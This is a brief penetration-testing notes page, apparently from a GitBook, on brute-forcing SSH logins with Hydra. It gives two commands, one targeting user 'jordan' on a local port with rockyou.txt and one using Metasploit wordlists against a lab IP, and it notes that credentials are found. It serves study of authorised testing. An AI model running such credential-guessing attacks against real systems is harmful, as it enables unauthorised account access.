---
icon: terminal
description: SSH brute force testing with Hydra against fixed usernames and wordlists.
layout:
  description:
    visible: false
---

# SSH - Brute Force Attack

1. Launch a brute force attack with **Hydra**:

```bash
hydra -l jordan -P /path/to/wordlists/rockyou.txt ssh://127.0.0.1 -s 2222 -t 15
```

2. Valid credentials are found.

<figure><img src="../../.gitbook/assets/Pasted image 20230809191938.png" alt=""><figcaption></figcaption></figure>

**SSH brute force with common user and password wordlists**

{% code overflow="wrap" %}
```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-frameword/data/wordlists/unix_passwords.txt 10.10.10.10. -t 4 ssh
```
{% endcode %}
